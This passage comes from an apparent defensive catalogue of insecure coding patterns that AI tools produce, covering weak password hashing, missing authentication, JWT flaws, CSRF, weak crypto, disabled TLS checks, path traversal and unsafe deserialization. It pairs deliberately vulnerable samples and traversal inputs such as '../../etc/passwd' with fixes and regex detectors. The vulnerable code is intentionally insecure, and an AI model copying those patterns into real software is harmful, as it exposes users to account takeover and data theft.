# Pattern 3: SHA-256 with salt but not a KDF
import os
def hash_password(password):
    salt = os.urandom(16)
    hashed = hashlib.sha256(salt + password.encode()).hexdigest()
    return salt.hex() + ':' + hashed
# Problem: Still only ONE iteration — GPU can crack in milliseconds
```

**JavaScript:**
```javascript
const crypto = require('crypto');

// Pattern 1: MD5
function hashPassword(password) {
  return crypto.createHash('md5').update(password).digest('hex');
}

// Pattern 2: SHA-256
function hashPassword(password) {
  return crypto.createHash('sha256').update(password).digest('hex');
}
```

**Java:**
```java
// AI-generated password hashing
MessageDigest md = MessageDigest.getInstance("SHA-256");
byte[] hash = md.digest(password.getBytes(StandardCharsets.UTF_8));
```

**The "almost right" version:**
```python
import hashlib
def hash_password(password):
    salt = os.urandom(16)
    # Uses PBKDF2 but with too few iterations
    hashed = hashlib.pbkdf2_hmac('sha256', password.encode(), salt, iterations=1000)
    # 1000 iterations was adequate in 2005. OWASP recommends 600,000+ for SHA-256
    return salt.hex() + ':' + hashed.hex()
```

#### Correct/Fixed Code Examples

**Python (Argon2id — recommended by OWASP):**
```python
from argon2 import PasswordHasher

ph = PasswordHasher(
    time_cost=3,
    memory_cost=65536,  # 64MB
    parallelism=4,
    hash_len=32,
    type=argon2.Type.ID
)

def hash_password(password):
    return ph.hash(password)

def verify_password(password, hash_str):
    try:
        return ph.verify(hash_str, password)
    except argon2.exceptions.VerifyMismatchError:
        return False
```

**Python (bcrypt — also acceptable):**
```python
import bcrypt

def hash_password(password):
    return bcrypt.hashpw(password.encode(), bcrypt.gensalt(rounds=12)).decode()

def verify_password(password, hash_str):
    return bcrypt.checkpw(password.encode(), hash_str.encode())
```

**JavaScript:**
```javascript
const bcrypt = require('bcrypt');
const SALT_ROUNDS = 12;

async function hashPassword(password) {
  return bcrypt.hash(password, SALT_ROUNDS);
}

async function verifyPassword(password, hash) {
  return bcrypt.compare(password, hash);
}
```

#### Detection Strategy

**AST patterns:**
- Calls to `hashlib.md5()`, `hashlib.sha1()`, `hashlib.sha256()` where the variable name or surrounding function name contains "password"
- `crypto.createHash('md5'|'sha1'|'sha256')` in password context
- `MessageDigest.getInstance("MD5"|"SHA-1"|"SHA-256")` in password context
- `hashlib.pbkdf2_hmac` with `iterations` < 100000

**Regex patterns:**
```
(?i)(?:password|passwd).*(?:md5|sha1|sha256|sha-256)\s*\(
(?i)(?:md5|sha1|sha256).*(?:password|passwd)
createHash\s*\(\s*['"](?:md5|sha1|sha256)['"]\s*\)
MessageDigest\.getInstance\s*\(\s*["'](?:MD5|SHA-1|SHA-256)["']\s*\)
pbkdf2_hmac.*iterations\s*=\s*(?:\d{1,4})\b
```

**False positive considerations:**
- MD5/SHA-256 used for file integrity checks, cache keys, or non-security hashing (perfectly fine)
- HMAC-SHA-256 for message authentication (fine)
- Context matters: need to trace whether the hash input is a password

#### Auto-Fix Feasibility

**Yes for simple cases.** Replace `hashlib.md5/sha256` in password context with `bcrypt.hashpw()` or `argon2.PasswordHasher().hash()`. The verification function must also be updated. Storage format changes may require database migration.

---

### VC-020: Missing Authentication on Routes

**CWE Mapping:** CWE-306 (Missing Authentication for Critical Function), CWE-862 (Missing Authorization)
**Severity:** CRITICAL
**CVSS v3.1 Estimate:** 7.5-9.8
**Prevalence in AI code:** Most universal vulnerability per DryRun Security 2026 — appeared across ALL three AI agents in both test applications. WebSocket auth was missing from EVERY final codebase.
**Languages affected:** All web frameworks
**AI tools known to produce this:** Claude Code, OpenAI Codex, Google Gemini (DryRun 2026); all others

#### Why AI Produces This

AI generates routes one at a time, focused on the business logic of each endpoint. Authentication is a cross-cutting concern that needs to be applied consistently across all routes. The model doesn't maintain a mental model of "which routes need auth" — it generates each handler in isolation. The model is especially bad at WebSocket authentication because WebSocket examples in training data rarely include auth.

#### Vulnerable Code Examples

**Express.js:**
```javascript
// AI generates CRUD routes without auth middleware
const router = express.Router();

router.get('/api/users', async (req, res) => {
  const users = await User.findAll();
  res.json(users); // CWE-306: no auth
});

router.get('/api/users/:id', async (req, res) => {
  const user = await User.findByPk(req.params.id);
  res.json(user); // Returns any user's data to anyone
});

router.put('/api/users/:id', async (req, res) => {
  await User.update(req.body, { where: { id: req.params.id } });
  res.json({ success: true }); // Anyone can modify any user
});

router.delete('/api/users/:id', async (req, res) => {
  await User.destroy({ where: { id: req.params.id } });
  res.json({ success: true }); // Anyone can delete any user
});

// WebSocket with no auth (DryRun found this in 100% of AI codebases)
const wss = new WebSocket.Server({ server });
wss.on('connection', (ws) => {
  ws.on('message', (data) => {
    handleMessage(JSON.parse(data)); // No identity verification
  });
});
```

**Python (FastAPI):**
```python
# AI generates endpoints without Depends(get_current_user)
@app.get("/api/admin/users")
async def list_users():
    return await User.all()  # No auth, no role check

@app.delete("/api/admin/users/{user_id}")
async def delete_user(user_id: int):
    user = await User.get(id=user_id)
    await user.delete()
    return {"success": True}  # Unauthenticated admin operation
```

**Django REST Framework:**
```python
# Missing authentication_classes and permission_classes
class UserViewSet(viewsets.ModelViewSet):
    queryset = User.objects.all()
    serializer_class = UserSerializer
    # DEFAULT: AllowAny if not configured globally
```

**The "almost right" version — auth exists but no authorization:**
```javascript
// Has auth middleware but no authorization check (IDOR)
router.get('/api/users/:id/profile', authMiddleware, async (req, res) => {
  // Checks that user is logged in, but...
  const user = await User.findByPk(req.params.id);
  res.json(user); // ...returns ANY user's profile, not just their own
  // Should check: req.params.id === req.user.id || req.user.isAdmin
});
```

#### Correct/Fixed Code Examples

**Express.js:**
```javascript
const { authenticate, authorize } = require('./middleware/auth');

// Apply auth to all /api routes
router.use('/api', authenticate);

router.get('/api/users', authorize('admin'), async (req, res) => {
  const users = await User.findAll();
  res.json(users);
});

router.get('/api/users/:id', async (req, res) => {
  // Authorization: can only access own profile unless admin
  if (req.params.id !== req.user.id && !req.user.isAdmin) {
    return res.status(403).json({ error: 'Forbidden' });
  }
  const user = await User.findByPk(req.params.id);
  res.json(user);
});

// WebSocket with auth
wss.on('connection', (ws, req) => {
  const token = new URL(req.url, 'http://localhost').searchParams.get('token');
  try {
    const user = jwt.verify(token, process.env.JWT_SECRET, { algorithms: ['HS256'] });
    ws.userId = user.id;
  } catch (err) {
    ws.close(4001, 'Unauthorized');
    return;
  }
  ws.on('message', (data) => handleMessage(ws, JSON.parse(data)));
});
```

#### Detection Strategy

**AST patterns:**
- Express: `router.get/post/put/delete()` or `app.get/post/put/delete()` where handler array has no middleware function before the final handler (middleware typically doesn't have `res.json/send` calls)
- FastAPI: `@app.get/post/put/delete` decorated functions without `Depends(get_current_user)` or equivalent in parameters
- Django: ViewSet classes without `authentication_classes` or `permission_classes` attributes
- WebSocket: `wss.on('connection', ...)` handler without JWT/token verification logic

**Regex patterns:**
```
# Express routes without middleware
app\.(get|post|put|delete|patch)\s*\(\s*['"]\/api\/.*['"]\s*,\s*async\s*\(req
router\.(get|post|put|delete|patch)\s*\(\s*['"].*['"]\s*,\s*async\s*\(req

# FastAPI without Depends
@app\.(get|post|put|delete)\s*\(.*\)\s*\nasync\s+def\s+\w+\([^)]*(?!Depends)

# WebSocket without auth
\.on\s*\(\s*['"]connection['"]\s*,\s*\(ws[^)]*\)\s*=>\s*\{(?![\s\S]*verify)
```

**Semantic analysis:** This requires checking that the route path pattern suggests sensitive operations (/admin, /api/users, /api/settings, etc.) AND that no auth middleware is present.

#### Auto-Fix Feasibility

**Partially automatable.** Can add auth middleware to unprotected routes, but the correct permission level requires human judgment. Can flag and suggest, but shouldn't auto-apply auth requirements blindly.

---

### VC-021: Insecure JWT Configuration

**CWE Mapping:** CWE-345 (Insufficient Verification of Data Authenticity), CWE-347 (Improper Verification of Cryptographic Signature)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 7.5-9.1
**Prevalence in AI code:** 6 critical JWT CVEs in 2025 alone; ubiquitous in AI-generated auth code
**Languages affected:** JavaScript, Python, Java, Go
**AI tools known to produce this:** All major AI tools

#### Why AI Produces This

JWT libraries have permissive defaults. `jwt.sign()` without options uses HS256 with whatever secret is provided, no expiry, and no issuer/audience validation. `jwt.verify()` without an `algorithms` whitelist accepts whatever algorithm the token claims, enabling algorithm confusion attacks (CVE pattern). AI generates the minimal working code.

#### Vulnerable Code Examples

**JavaScript:**
```javascript
const jwt = require('jsonwebtoken');

// Pattern 1: Hardcoded weak secret + no expiry + no algorithm enforcement
const token = jwt.sign({ userId: user.id, role: 'admin' }, 'secret');
const decoded = jwt.verify(token, 'secret'); // No algorithms option!

// Pattern 2: No expiry — token valid forever
const token = jwt.sign({ userId: user.id }, process.env.JWT_SECRET);
// Missing expiresIn — if token is stolen, it never expires

// Pattern 3: Algorithm confusion vulnerability
// If app uses RS256 but attacker sends HS256 token signed with the public key:
const decoded = jwt.verify(token, publicKey); // Accepts ANY algorithm!

// Pattern 4: Sensitive data in unencrypted payload
const token = jwt.sign({
  userId: user.id,
  email: user.email,
  ssn: user.ssn,        // PII in plaintext JWT!
  creditCard: user.card  // Payment data in plaintext JWT!
}, secret);
```

**Python:**
```python
import jwt

# Pattern 1: Allowing 'none' algorithm
decoded = jwt.decode(token, 'secret', algorithms=['none', 'HS256'])
# Attack: change algorithm to 'none', remove signature

# Pattern 2: Weak secret
token = jwt.encode({'user_id': 1}, 'secret', algorithm='HS256')
# 'secret' is in every dictionary attack wordlist
```

#### Correct/Fixed Code Examples

**JavaScript:**
```javascript
const jwt = require('jsonwebtoken');

const JWT_CONFIG = {
  secret: process.env.JWT_SECRET,  // min 256-bit entropy
  signOptions: {
    algorithm: 'HS256',
    expiresIn: '15m',        // Short-lived access tokens
    issuer: 'myapp',
    audience: 'myapp-client',
  },
  verifyOptions: {
    algorithms: ['HS256'],    // NEVER include 'none'
    issuer: 'myapp',
    audience: 'myapp-client',
  }
};

function signToken(payload) {
  // Don't include sensitive data in payload
  const safePayload = { userId: payload.userId, role: payload.role };
  return jwt.sign(safePayload, JWT_CONFIG.secret, JWT_CONFIG.signOptions);
}

function verifyToken(token) {
  return jwt.verify(token, JWT_CONFIG.secret, JWT_CONFIG.verifyOptions);
}
```

#### Detection Strategy

**AST patterns:**
- `jwt.sign()` without `expiresIn` in options
- `jwt.verify()` without `algorithms` in options
- `jwt.sign()` or `jwt.verify()` with string literal as secret
- `jwt.decode()` with `algorithms` containing `'none'`

**Regex patterns:**
```
jwt\.sign\s*\([^)]*,\s*['"][^'"]{1,20}['"]  # Short/weak secret
jwt\.verify\s*\([^)]*\)(?!.*algorithms)      # Missing algorithms
jwt\.decode\s*\([^)]*['"]none['"]            # Allowing none algorithm
jwt\.sign\s*\([^)]*\)(?!.*expiresIn)         # Missing expiry
```

#### Auto-Fix Feasibility

**Partially automatable.** Add `algorithms` to verify, add `expiresIn` to sign, replace hardcoded secret with env var. Cannot determine the correct expiry duration or audience values automatically.

---

### VC-022: Missing CSRF Protection

**CWE Mapping:** CWE-352 (Cross-Site Request Forgery)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 6.5-8.0
**Prevalence in AI code:** Common in SPA + API architectures where AI skips CSRF entirely
**Languages affected:** Python (Django, Flask), JavaScript (Express), Java (Spring)
**AI tools known to produce this:** All major AI tools, especially for API-only backends

#### Vulnerable Code Examples

**Django (disabling CSRF to "fix" SPA errors):**
```python
from django.views.decorators.csrf import csrf_exempt

@csrf_exempt  # CWE-352: AI adds this to resolve SPA CSRF errors
@api_view(['POST'])
def transfer_funds(request):
    amount = request.data['amount']
    to_account = request.data['to_account']
    perform_transfer(request.user, to_account, amount)
    return Response({'success': True})
```

**Express.js (no CSRF at all):**
```javascript
// AI-generated Express app — no CSRF middleware anywhere
app.post('/api/transfer', authMiddleware, async (req, res) => {
  await transferFunds(req.user.id, req.body.to, req.body.amount);
  res.json({ success: true });
});
```

#### Correct/Fixed Code Examples

**Django (proper SPA CSRF):**
```python
# settings.py
CSRF_COOKIE_HTTPONLY = False  # SPA needs to read the CSRF cookie
CSRF_COOKIE_SAMESITE = 'Strict'
CSRF_COOKIE_SECURE = True
CSRF_TRUSTED_ORIGINS = ['https://app.example.com']

# View — do NOT use @csrf_exempt
@api_view(['POST'])
@permission_classes([IsAuthenticated])
def transfer_funds(request):
    # Django automatically validates CSRF token from X-CSRFToken header
    amount = request.data['amount']
    to_account = request.data['to_account']
    perform_transfer(request.user, to_account, amount)
    return Response({'success': True})
```

#### Detection Strategy

**Regex:**
```
@csrf_exempt
csrf_exempt\s*\(
csrfProtection\s*:\s*false
disable.*csrf
```

**AST pattern:** Decorator `@csrf_exempt` on any view that performs state-changing operations.

---

### VC-023: Insecure Cookie Configuration

**CWE Mapping:** CWE-614 (Missing Secure flag), CWE-1004 (Missing HttpOnly flag)
**Severity:** MEDIUM
**CVSS v3.1 Estimate:** 5.3-6.5
**Prevalence in AI code:** Very common; AI generates cookie config without security flags
**Languages affected:** JavaScript (Express), Python (Flask, Django), Java (Spring)

#### Vulnerable Code Examples

```javascript
// Express session without security flags
app.use(session({
  secret: 'keyboard cat',
  cookie: {}  // No httpOnly, secure, sameSite
}));

// Manual cookie — missing all security attributes
res.cookie('session', token, {
  maxAge: 86400000
  // Missing: httpOnly, secure, sameSite
});
```

#### Correct/Fixed Code Examples

```javascript
app.use(session({
  secret: process.env.SESSION_SECRET,
  resave: false,
  saveUninitialized: false,
  cookie: {
    httpOnly: true,      // Prevents JS access (XSS mitigation)
    secure: true,        // HTTPS only
    sameSite: 'strict',  // CSRF mitigation
    maxAge: 15 * 60 * 1000,  // 15 minutes
    domain: '.example.com'
  },
  store: new RedisStore({ client: redisClient })
}));
```

#### Detection Strategy

**Regex:**
```
cookie\s*:\s*\{[^}]*\}(?!.*httpOnly\s*:\s*true)
Set-Cookie.*(?!.*HttpOnly)
SESSION_COOKIE_HTTPONLY\s*=\s*False
SESSION_COOKIE_SECURE\s*=\s*False
```

---

### VC-024: Broken Session Management

**CWE Mapping:** CWE-384 (Session Fixation), CWE-613 (Insufficient Session Expiration)
**Severity:** MEDIUM
**CVSS v3.1 Estimate:** 5.4-7.5
**Prevalence in AI code:** Common; AI doesn't regenerate session ID on login
**Languages affected:** All web frameworks

#### Vulnerable Code Examples

```python
# Flask — no session regeneration on login
@app.route('/login', methods=['POST'])
def login():
    user = authenticate(request.form['username'], request.form['password'])
    if user:
        session['user_id'] = user.id  # Session fixation: same session ID
        return redirect('/dashboard')
```

```javascript
// Express — no session regeneration
app.post('/login', (req, res) => {
  // Same session ID before and after auth — session fixation
  req.session.userId = user.id;
  res.redirect('/dashboard');
});
```

#### Correct/Fixed Code Examples

```javascript
app.post('/login', (req, res) => {
  req.session.regenerate((err) => {  // New session ID
    if (err) return next(err);
    req.session.userId = user.id;
    req.session.save((err) => {
      if (err) return next(err);
      res.redirect('/dashboard');
    });
  });
});
```

---

## Category 4: Cryptography

### VC-025: Insufficiently Random Values

**CWE Mapping:** CWE-330 (Use of Insufficiently Random Values), CWE-338 (Cryptographically Weak PRNG)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 7.5-8.1
**Prevalence in AI code:** **18.15% of all weaknesses** — the #1 most common CWE in AI code (Fu et al.)
**Languages affected:** JavaScript, Python, Java, Go
**AI tools known to produce this:** All major AI tools — this is the single most common AI vulnerability

#### Why AI Produces This

`Math.random()` and `random.random()` are the most frequently used random functions in training data. They appear in games, simulations, UI animations, and thousands of code examples. The model defaults to them for all randomness needs, including security-sensitive ones (token generation, password reset codes, OTP generation, session IDs).

#### Vulnerable Code Examples

**JavaScript:**
```javascript
// Pattern 1: Token generation
function generateToken() {
  return Math.random().toString(36).substring(2);
}

// Pattern 2: OTP generation
function generateOTP() {
  return Math.floor(Math.random() * 1000000).toString().padStart(6, '0');
}

// Pattern 3: Session ID
function createSessionId() {
  return 'sess_' + Math.random().toString(36).substr(2, 9);
}

// Pattern 4: Password reset token
function generateResetToken() {
  return Math.random().toString(16).slice(2) + Math.random().toString(16).slice(2);
}
```

**Python:**
```python
import random

# Pattern 1: Token generation
def generate_token():
    return ''.join(random.choices('abcdef0123456789', k=32))

# Pattern 2: OTP
def generate_otp():
    return str(random.randint(100000, 999999))

# Pattern 3: Password reset
def generate_reset_code():
    return str(random.random())[2:10]
```

**Java:**
```java
// Pattern 1: java.util.Random (not cryptographically secure)
Random random = new Random();
String token = Long.toHexString(random.nextLong());
```

#### Correct/Fixed Code Examples

**JavaScript:**
```javascript
const crypto = require('crypto');

function generateToken() {
  return crypto.randomBytes(32).toString('hex');
}

function generateOTP() {
  return crypto.randomInt(100000, 999999).toString();
}

function createSessionId() {
  return 'sess_' + crypto.randomBytes(18).toString('base64url');
}
```

**Python:**
```python
import secrets

def generate_token():
    return secrets.token_hex(32)

def generate_otp():
    return f"{secrets.randbelow(1000000):06d}"

def generate_reset_code():
    return secrets.token_urlsafe(32)
```

**Java:**
```java
SecureRandom secureRandom = SecureRandom.getInstanceStrong();
byte[] tokenBytes = new byte[32];
secureRandom.nextBytes(tokenBytes);
String token = Base64.getUrlEncoder().withoutPadding().encodeToString(tokenBytes);
```

#### Detection Strategy

**AST patterns:**
- `Math.random()` used in security context (token, session, OTP, password, key, secret, nonce)
- `random.random()`, `random.randint()`, `random.choices()` in security context
- `new Random()` (Java) in security context
- `rand.Intn()` (Go) in security context

**Regex patterns:**
```
Math\.random\s*\(\)
(?<!\.)random\.(random|randint|choice|choices|sample|shuffle)\s*\(
new\s+Random\s*\(
rand\.(Intn|Int63|Float64)\s*\(
```

**Semantic analysis:** The key challenge is distinguishing security-sensitive uses from non-security uses. Look for function/variable names containing: token, secret, key, password, session, otp, nonce, salt, reset, verify, auth.

**False positive considerations:**
- `Math.random()` used for UI animations, shuffling display order, A/B testing (non-security)
- `random` module used for generating test data

#### Auto-Fix Feasibility

**Yes — highly automatable.**
- JS: Replace `Math.random()` with `crypto.randomBytes()` or `crypto.randomInt()`
- Python: Replace `random` with `secrets`
- Java: Replace `new Random()` with `SecureRandom.getInstanceStrong()`

---

### VC-026: Weak Encryption Algorithms

**CWE Mapping:** CWE-327 (Broken or Risky Cryptographic Algorithm)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 7.4-8.1
**Languages affected:** All languages
**AI tools known to produce this:** All — DeepSeek-R1 specifically documented

#### Vulnerable Code Examples

**Python:**
```python
from Crypto.Cipher import DES, Blowfish, ARC4

# DES — 56-bit key, breakable
cipher = DES.new(key, DES.MODE_CBC, iv)

# RC4 — stream cipher with known biases
cipher = ARC4.new(key)

# RSA with small key
from Crypto.PublicKey import RSA
key = RSA.generate(1024)  # NIST deprecated < 2048 bits
```

**JavaScript:**
```javascript
// DES
const cipher = crypto.createCipheriv('des-cbc', key, iv);

// RC4
const cipher = crypto.createCipheriv('rc4', key, '');
```

#### Correct/Fixed Code Examples

```python
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
import os

# AES-256-GCM (authenticated encryption)
key = AESGCM.generate_key(bit_length=256)
aesgcm = AESGCM(key)
nonce = os.urandom(12)
ciphertext = aesgcm.encrypt(nonce, plaintext, associated_data)

# RSA with adequate key size
from Crypto.PublicKey import RSA
key = RSA.generate(4096)
```

#### Detection Strategy

**Regex:**
```
(?i)(des|rc4|rc2|blowfish|3des|des3|desx)
createCipher(?:iv)?\s*\(\s*['"](?:des|rc4|rc2|bf|blowfish)
RSA\.generate\s*\(\s*(?:512|768|1024)\s*\)
```

---

### VC-027: Hardcoded IVs and Nonces

**CWE Mapping:** CWE-329 (Not Using an Unpredictable IV with CBC Mode)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 5.9-7.5
**Languages affected:** All languages
**AI tools known to produce this:** All major AI tools

#### Vulnerable Code Examples

```python
# Pattern 1: All-zeros IV
iv = b'\x00' * 16
cipher = AES.new(key, AES.MODE_CBC, iv)

# Pattern 2: Hardcoded string as IV
iv = b'1234567890123456'
cipher = AES.new(key, AES.MODE_CBC, iv)
```

```javascript
// Hardcoded IV
const iv = Buffer.from('0000000000000000', 'hex');
const cipher = crypto.createCipheriv('aes-256-cbc', key, iv);
```

#### Correct/Fixed Code Examples

```python
import os
from Crypto.Cipher import AES

# Random IV for every encryption operation
iv = os.urandom(16)
cipher = AES.new(key, AES.MODE_CBC, iv)
ciphertext = cipher.encrypt(pad(plaintext, AES.block_size))
# Store IV with ciphertext: iv + ciphertext
```

#### Detection Strategy

**Regex:**
```
iv\s*=\s*b['"]\\x00
iv\s*=\s*b['"][^'"]{16}['"]
iv\s*=\s*Buffer\.from\s*\(\s*['"]0+['"]
iv\s*=\s*bytes\s*\(\s*16\s*\)
nonce\s*=\s*b['"]
```

---

### VC-028: ECB Mode Usage

**CWE Mapping:** CWE-327
**Severity:** MEDIUM
**CVSS v3.1 Estimate:** 5.9-7.5
**Languages affected:** All languages

#### Vulnerable Code Examples

```python
# ECB mode — identical plaintext blocks produce identical ciphertext blocks
cipher = AES.new(key, AES.MODE_ECB)
```

```java
Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
```

#### Detection Strategy

**Regex:**
```
MODE_ECB
AES/ECB
createCipheriv\s*\(\s*['"].*ecb
```

---

### VC-029: Disabled TLS Verification

**CWE Mapping:** CWE-295 (Improper Certificate Validation)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 5.9-7.4
**Prevalence in AI code:** Common; AI disables verification to "fix" SSL errors during development
**Languages affected:** Python, JavaScript, Java, Go

#### Vulnerable Code Examples

```python
# Python requests
response = requests.get(url, verify=False)

# Python urllib3 — suppresses the warning too
import urllib3
urllib3.disable_warnings()
response = requests.get(url, verify=False)

# Python SSL context
import ssl
context = ssl.create_default_context()
context.check_hostname = False
context.verify_mode = ssl.CERT_NONE
```

```javascript
// Node.js — disables for ALL requests in process
process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';

// Per-request
const agent = new https.Agent({ rejectUnauthorized: false });
axios.get(url, { httpsAgent: agent });
```

```go
// Go
tr := &http.Transport{
    TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
}
```

#### Detection Strategy

**Regex:**
```
verify\s*=\s*False
CERT_NONE
check_hostname\s*=\s*False
NODE_TLS_REJECT_UNAUTHORIZED.*0
rejectUnauthorized\s*:\s*false
InsecureSkipVerify\s*:\s*true
disable_warnings
```

#### Auto-Fix Feasibility

**Yes.** Remove `verify=False`, remove `rejectUnauthorized: false`, etc. If there's a legitimate cert issue, suggest configuring a custom CA bundle instead.

---

## Category 5: Input Validation & Data Handling

### VC-030: Path Traversal

**CWE Mapping:** CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 7.5-8.6
**Prevalence in AI code:** 4.62% of all weaknesses (Fu et al.)
**Languages affected:** All languages
**AI tools known to produce this:** All major AI tools

#### Vulnerable Code Examples

**Python (Flask):**
```python
@app.route('/files/<path:filename>')
def serve_file(filename):
    return send_file(f'/data/uploads/{filename}')
    # Attack: filename = ../../etc/passwd

# Pattern 2: os.path.join doesn't prevent traversal
@app.route('/download')
def download():
    filename = request.args.get('file')
    filepath = os.path.join('/data/uploads', filename)
    return send_file(filepath)
    # os.path.join('/data/uploads', '/etc/passwd') → '/etc/passwd'
```

**JavaScript:**
```javascript
app.get('/files/:name', (req, res) => {
  const filePath = path.join(__dirname, 'uploads', req.params.name);
  res.sendFile(filePath);
  // Attack: name = ../../../etc/passwd
});
```

#### Correct/Fixed Code Examples

```python
import os

@app.route('/download')
def download():
    filename = request.args.get('file')
    # Resolve and validate path
    base_dir = os.path.realpath('/data/uploads')
    filepath = os.path.realpath(os.path.join(base_dir, filename))

    if not filepath.startswith(base_dir + os.sep):
        abort(403)

    if not os.path.isfile(filepath):
        abort(404)

    return send_file(filepath)
```

```javascript
const path = require('path');

app.get('/files/:name', (req, res) => {
  const baseDir = path.resolve(__dirname, 'uploads');
  const filePath = path.resolve(baseDir, req.params.name);

  if (!filePath.startsWith(baseDir + path.sep)) {
    return res.status(403).json({ error: 'Forbidden' });
  }

  res.sendFile(filePath);
});
```

#### Detection Strategy

**AST patterns:**
- `send_file()`, `res.sendFile()`, `open()`, `fs.readFile()` where the path argument includes user input and no `realpath` + `startswith` validation is present
- `os.path.join()` / `path.join()` where one argument is from request data

**Regex:**
```
send_file\s*\(\s*f['"].*\{
sendFile\s*\(.*req\.(params|query)
open\s*\(.*req\.(params|query|body)
path\.join\s*\(.*req\.(params|query)
os\.path\.join\s*\(.*request\.
```

---

### VC-031: Insecure File Upload

**CWE Mapping:** CWE-434 (Unrestricted Upload of File with Dangerous Type)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 7.5-9.1
**Languages affected:** All web languages
**AI tools known to produce this:** All major AI tools

#### Vulnerable Code Examples

```python
# Pattern 1: No validation at all
@app.route('/upload', methods=['POST'])
def upload():
    file = request.files['file']
    file.save(os.path.join('uploads', file.filename))
    return jsonify({'success': True})
    # Problems: no type check, no size limit, uses original filename (path traversal)
```

```javascript
// Pattern 1: No type or size validation
app.post('/upload', upload.single('file'), (req, res) => {
  res.json({ path: req.file.path });
});
```

#### Correct/Fixed Code Examples

```python
import uuid
from werkzeug.utils import secure_filename

ALLOWED_EXTENSIONS = {'png', 'jpg', 'jpeg', 'gif', 'pdf'}
MAX_FILE_SIZE = 10 * 1024 * 1024  # 10MB

@app.route('/upload', methods=['POST'])
def upload():
    file = request.files.get('file')
    if not file:
        return jsonify(error='No file'), 400

    # Check file size
    file.seek(0, os.SEEK_END)
    size = file.tell()
    file.seek(0)
    if size > MAX_FILE_SIZE:
        return jsonify(error='File too large'), 413

    # Validate extension
    filename = secure_filename(file.filename)
    ext = filename.rsplit('.', 1)[-1].lower() if '.' in filename else ''
    if ext not in ALLOWED_EXTENSIONS:
        return jsonify(error='File type not allowed'), 400

    # Validate content type (don't trust Content-Type header alone)
    import magic
    mime = magic.from_buffer(file.read(2048), mime=True)
    file.seek(0)
    allowed_mimes = {'image/png', 'image/jpeg', 'image/gif', 'application/pdf'}
    if mime not in allowed_mimes:
        return jsonify(error='Invalid file content'), 400

    # Generate safe filename
    safe_name = f"{uuid.uuid4().hex}.{ext}"
    file.save(os.path.join('uploads', safe_name))
    return jsonify({'filename': safe_name})
```

#### Detection Strategy

**AST patterns:**
- File upload handling (multer, werkzeug, Spring MultipartFile) without:
  - Extension/MIME type validation
  - Size limit check
  - Filename sanitization

**Regex:**
```
file\.save\s*\(.*file\.filename  # Using original filename
upload\.single\s*\(              # multer without fileFilter
```

---

### VC-032: Insecure Deserialization

**CWE Mapping:** CWE-502 (Deserialization of Untrusted Data)
**Severity:** CRITICAL
**CVSS v3.1 Estimate:** 8.1-9.8
**Languages affected:** Python, Java, JavaScript, PHP, Ruby
**AI tools known to produce this:** All major AI tools

#### Vulnerable Code Examples

**Python:**
```python
import pickle, yaml

# Pattern 1: pickle.loads with user data
@app.route('/api/process', methods=['POST'])
def process():
    data = pickle.loads(request.data)  # Arbitrary code execution
    return jsonify(result=process_data(data))

# Pattern 2: yaml.load without SafeLoader
config = yaml.load(request.data)  # Can execute arbitrary Python
```

**Java:**
```java
// ObjectInputStream with untrusted data
ObjectInputStream ois = new ObjectInputStream(request.getInputStream());
Object obj = ois.readObject();  // Arbitrary code execution via gadget chains
```

**JavaScript:**
```javascript
// node-serialize
const serialize = require('node-serialize');
const obj = serialize.unserialize(req.body.data); // RCE possible
```

#### Correct/Fixed Code Examples

```python
# Use JSON instead of pickle for data exchange
import json
data = json.loads(request.data)

# If YAML is needed, use SafeLoader
config = yaml.safe_load(request.data)
```

#### Detection Strategy

**Regex:**
```
pickle\.loads?\s*\(
yaml\.load\s*\([^)]*(?!Loader\s*=\s*yaml\.SafeLoader)
yaml\.load\s*\([^)]*\)(?!.*SafeLoader)
ObjectInputStream.*readObject
unserialize\s*\(
Marshal\.load\s*\(
```

---

### VC-033: Regular Expression DoS (ReDoS)

**CWE Mapping:** CWE-1333 (Inefficient Regular Expression Complexity)
**Severity:** MEDIUM
**CVSS v3.1 Estimate:** 5.3-7.5
**Languages affected:** JavaScript (single-threaded — most impacted), Python, Java
**AI tools known to produce this:** All major AI tools

#### Vulnerable Code Examples

```javascript
// Catastrophic backtracking patterns AI generates
const emailRegex = /^([a-zA-Z0-9]+)+@([a-zA-Z0-9]+\.)+[a-zA-Z]{2,}$/;
// Nested quantifiers: ([a-zA-Z0-9]+)+ causes exponential backtracking

const urlRegex = /^(https?:\/\/)?([\da-z\.-]+)\.([a-z\.]{2,6})([\/\w \.-]*)*\/?$/;
// ([\/\w \.-]*)* — nested quantifiers again

// Email validation that causes ReDoS
const email = req.body.email;
if (!emailRegex.test(email)) {  // Can hang for seconds on crafted input
  return res.status(400).json({ error: 'Invalid email' });
}
```

#### Correct/Fixed Code Examples

```javascript
// Use a well-tested library instead of custom regex
const validator = require('validator');
if (!validator.isEmail(email)) {
  return res.status(400).json({ error: 'Invalid email' });
}

// Or use a simple, non-backtracking regex
const simpleEmailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;

// For Node.js 20+, use RegExp with 'v' flag for better guarantees
// Or set a timeout on regex execution
```

#### Detection Strategy

**Regex pattern analysis — look for:**
```
(\[.*\]\+)\+    # Nested quantifiers: ([...]+ )+
(\[.*\]\*)\*    # Nested quantifiers: ([...]* )*
(\.\*){2,}      # Multiple .* in sequence
(\w+)+          # Nested word quantifiers
```

**Tools:** Use `safe-regex` npm package or `recheck` for automated analysis.

---

### VC-034: Mass Assignment / Over-Posting

**CWE Mapping:** CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 6.5-8.1
**Languages affected:** JavaScript, Python, Ruby
**AI tools known to produce this:** All major AI tools

#### Vulnerable Code Examples

```javascript
// Express + Mongoose: spreading entire request body
app.put('/api/users/:id', authMiddleware, async (req, res) => {
  const user = await User.findByIdAndUpdate(req.params.id, req.body);
